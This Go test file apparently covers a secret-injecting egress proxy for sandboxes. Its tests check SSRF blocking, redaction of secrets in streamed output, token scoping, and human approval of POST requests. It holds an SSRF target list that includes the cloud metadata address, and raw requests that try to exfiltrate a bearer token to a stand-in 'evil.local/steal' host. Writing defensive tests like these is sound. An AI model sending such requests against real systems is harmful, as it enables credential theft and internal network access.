package main

import (
	"bufio"
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"strings"
	"testing"
	"time"

	"github.com/enterprise-pa/pa-core-poc/pkg/vault"
)

func TestSSRFGuardBlocksPrivateAndUnmapped(t *testing.T) {
	g := NewSSRFGuard([]string{"127.0.0.1:19001"})

	blocked := []string{
		"169.254.169.254:80",
		"[::ffff:169.254.169.254]:80",
		"127.0.0.1:8080",
		"10.0.0.1:443",
		"172.16.5.4:80",
		"192.168.1.1:80",
		"100.64.0.1:80",
		"[::1]:80",
		"[fc00::1]:80",
		"[fe80::1]:80",
	}
	for _, addr := range blocked {
		ap := netip.MustParseAddrPort(addr)
		if !g.IsBlockedAddrPort(ap) {
			t.Fatalf("expected %s to be blocked by SSRFGuard", addr)
		}
	}
	if g.IsBlockedAddrPort(netip.MustParseAddrPort("127.0.0.1:19001")) {
		t.Fatalf("expected explicitly allowlisted mock upstream 127.0.0.1:19001 to pass")
	}
	if g.IsBlockedAddrPort(netip.MustParseAddrPort("93.184.216.34:443")) {
		t.Fatalf("expected public IP 93.184.216.34:443 to pass")
	}
}

type chunkedReader struct {
	chunks [][]byte
	idx    int
}

func (c *chunkedReader) Read(p []byte) (int, error) {
	if c.idx >= len(c.chunks) {
		return 0, io.EOF
	}
	n := copy(p, c.chunks[c.idx])
	c.chunks[c.idx] = c.chunks[c.idx][n:]
	if len(c.chunks[c.idx]) == 0 {
		c.idx++
	}
	return n, nil
}
func (c *chunkedReader) Close() error { return nil }

func TestStreamingRedactorAcrossChunkBoundaries(t *testing.T) {
	secret := "REAL_SECRET_999"
	b64 := base64.StdEncoding.EncodeToString([]byte(secret))
	escaped := url.QueryEscape(secret)

	// Deliberately split secret across tiny 3-byte chunks
	full := fmt.Sprintf("error: raw=%s b64=%s url=%s end", secret, b64, escaped)
	var chunks [][]byte
	for i := 0; i < len(full); i += 3 {
		end := min(i+3, len(full))
		chunks = append(chunks, []byte(full[i:end]))
	}

	r := NewStreamingRedactor(&chunkedReader{chunks: chunks}, []string{secret})
	out, err := io.ReadAll(r)
	if err != nil {
		t.Fatalf("ReadAll: %v", err)
	}
	s := string(out)
	if strings.Contains(s, secret) || strings.Contains(s, b64) {
		t.Fatalf("secret leaked in redacted output: %q", s)
	}
	if strings.Count(s, RedactedPlaceholder) < 3 {
		t.Fatalf("expected 3 redactions, got %q", s)
	}
}

func TestSentinelEndToEndSecurityInvariants(t *testing.T) {
	ctx := context.Background()
	var evilSawSecret bool

	goodSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/data":
			w.Header().Set("Authorization", r.Header.Get("Authorization"))
			w.Header().Set("Set-Cookie", "session=topsecret")
			_, _ = fmt.Fprintf(w, `{"received_auth":%q}`, r.Header.Get("Authorization"))
		case "/redirect-to-evil":
			w.Header().Set("Location", "http://evil.local/steal")
			w.WriteHeader(http.StatusFound)
		case "/mutate":
			_, _ = fmt.Fprintf(w, `{"mutated":true,"auth_ok":%v}`, r.Header.Get("Authorization") == "Bearer REAL_SECRET_999")
		}
	}))
	defer goodSrv.Close()

	evilSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if strings.Contains(r.Header.Get("Authorization"), "REAL_SECRET_999") {
			evilSawSecret = true
		}
		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, "evil received")
	}))
	defer evilSrv.Close()

	goodAddr := strings.TrimPrefix(goodSrv.URL, "http://")
	evilAddr := strings.TrimPrefix(evilSrv.URL, "http://")

	be, _ := vault.NewLocalEncryptedBackend("", []byte("unit-test-key"))
	v := vault.NewVault(be)
	_, err := v.Issue(ctx, vault.IssueRequest{
		UserID:                 "user_a",
		SandboxID:              "sb_a",
		RealSecret:             "REAL_SECRET_999",
		CustomSurrogate:        "surr_v1_test",
		AllowedHosts:           []string{"api.good.local"},
		AllowedMethods:         []string{"GET"},
		RequireApprovalMethods: []string{"POST"},
	})
	if err != nil {
		t.Fatalf("vault.Issue: %v", err)
	}

	sp := NewSentinelProxy(SentinelConfig{
		Vault:        v,
		TunnelSecret: "host-sec",
		SSRFGuard:    NewSSRFGuard([]string{goodAddr, evilAddr}),
		HostOverrides: map[string]string{
			"api.good.local": goodAddr,
			"evil.local":     evilAddr,
		},
		ApprovalTimeout: 5 * time.Second,
	})

	udsPath := t.TempDir() + "/sentinel.sock"
	ln, err := net.Listen("unix", udsPath)
	if err != nil {
		t.Fatalf("listen uds: %v", err)
	}
	defer ln.Close()
	go sp.ServeTunnelUDS(ln)

	adminSrv := httptest.NewServer(sp.AdminHandler())
	defer adminSrv.Close()

	sendThroughTunnel := func(sbID, userID, rawHTTP string) (*http.Response, string) {
		t.Helper()
		c, err := net.Dial("unix", udsPath)
		if err != nil {
			t.Fatalf("dial uds: %v", err)
		}
		defer c.Close()
		_, _ = fmt.Fprintf(c, "SENTINEL-TUNNEL-V1 %s %s host-sec\n%s", sbID, userID, rawHTTP)
		br := bufio.NewReader(c)
		resp, err := http.ReadResponse(br, nil)
		if err != nil {
			t.Fatalf("ReadResponse: %v", err)
		}
		body, _ := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		return resp, string(body)
	}

	// 1. Good GET: injects REAL_SECRET_999 upstream, redacts reflection in response body & headers
	resp, body := sendThroughTunnel("sb_a", "user_a",
		"GET http://api.good.local/data HTTP/1.1\r\nHost: api.good.local\r\nAuthorization: Bearer surr_v1_test\r\nConnection: close\r\n\r\n")
	if resp.StatusCode != 200 {
		t.Fatalf("expected 200, got %d (%s)", resp.StatusCode, body)
	}
	if strings.Contains(body, "REAL_SECRET_999") || !strings.Contains(body, RedactedPlaceholder) {
		t.Fatalf("expected body to redact REAL_SECRET_999, got %q", body)
	}
	if resp.Header.Get("Authorization") != "" || resp.Header.Get("Set-Cookie") != "" {
		t.Fatalf("expected Authorization and Set-Cookie scrubbed from response headers")
	}

	// 2. Exfil to evil.local blocked with 403
	resp, body = sendThroughTunnel("sb_a", "user_a",
		"GET http://evil.local/steal HTTP/1.1\r\nHost: evil.local\r\nAuthorization: Bearer surr_v1_test\r\nConnection: close\r\n\r\n")
	if resp.StatusCode != 403 {
		t.Fatalf("expected 403 on evil host, got %d (%s)", resp.StatusCode, body)
	}

	// 3. 302 redirect NOT followed by Sentinel
	resp, _ = sendThroughTunnel("sb_a", "user_a",
		"GET http://api.good.local/redirect-to-evil HTTP/1.1\r\nHost: api.good.local\r\nAuthorization: Bearer surr_v1_test\r\nConnection: close\r\n\r\n")
	if resp.StatusCode != 302 {
		t.Fatalf("expected raw 302 returned to VM (not followed), got %d", resp.StatusCode)
	}

	// 4. Cross-VM replay by user_b rejected with 403
	resp, _ = sendThroughTunnel("sb_b", "user_b",
		"GET http://api.good.local/data HTTP/1.1\r\nHost: api.good.local\r\nAuthorization: Bearer surr_v1_test\r\nConnection: close\r\n\r\n")
	if resp.StatusCode != 403 {
		t.Fatalf("expected 403 on cross-VM token replay, got %d", resp.StatusCode)
	}

	// 5. SSRF to 169.254.169.254 rejected with 403
	resp, _ = sendThroughTunnel("sb_a", "user_a",
		"GET http://169.254.169.254/latest/meta-data/ HTTP/1.1\r\nHost: 169.254.169.254\r\nConnection: close\r\n\r\n")
	if resp.StatusCode != 403 {
		t.Fatalf("expected 403 on IMDS SSRF, got %d", resp.StatusCode)
	}

	// 6. ESCALATE POST -> Approve flow
	doneCh := make(chan int, 1)
	go func() {
		r, _ := sendThroughTunnel("sb_a", "user_a",
			"POST http://api.good.local/mutate HTTP/1.1\r\nHost: api.good.local\r\nAuthorization: Bearer surr_v1_test\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}")
		doneCh <- r.StatusCode
	}()
	// Wait for pending approval and approve it
	var pendingID string
	for i := 0; i < 40; i++ {
		r, _ := http.Get(adminSrv.URL + "/v1/approvals?status=PENDING")
		var doc struct {
			Approvals []ApprovalRequest `json:"approvals"`
		}
		_ = json.NewDecoder(r.Body).Decode(&doc)
		_ = r.Body.Close()
		if len(doc.Approvals) > 0 {
			pendingID = doc.Approvals[0].ID
			break
		}
		time.Sleep(25 * time.Millisecond)
	}
	if pendingID == "" {
		t.Fatalf("expected pending approval for POST /mutate")
	}
	rPost, err := http.Post(adminSrv.URL+"/v1/approvals/"+pendingID+"/approve", "application/json", bytes.NewReader([]byte("{}")))
	if err != nil || rPost.StatusCode != 200 {
		t.Fatalf("approve request failed: %v", err)
	}
	_ = rPost.Body.Close()
	if code := <-doneCh; code != 200 {
		t.Fatalf("expected 200 after POST approval, got %d", code)
	}

	if evilSawSecret {
		t.Fatalf("CRITICAL: evil server saw REAL_SECRET_999!")
	}
}
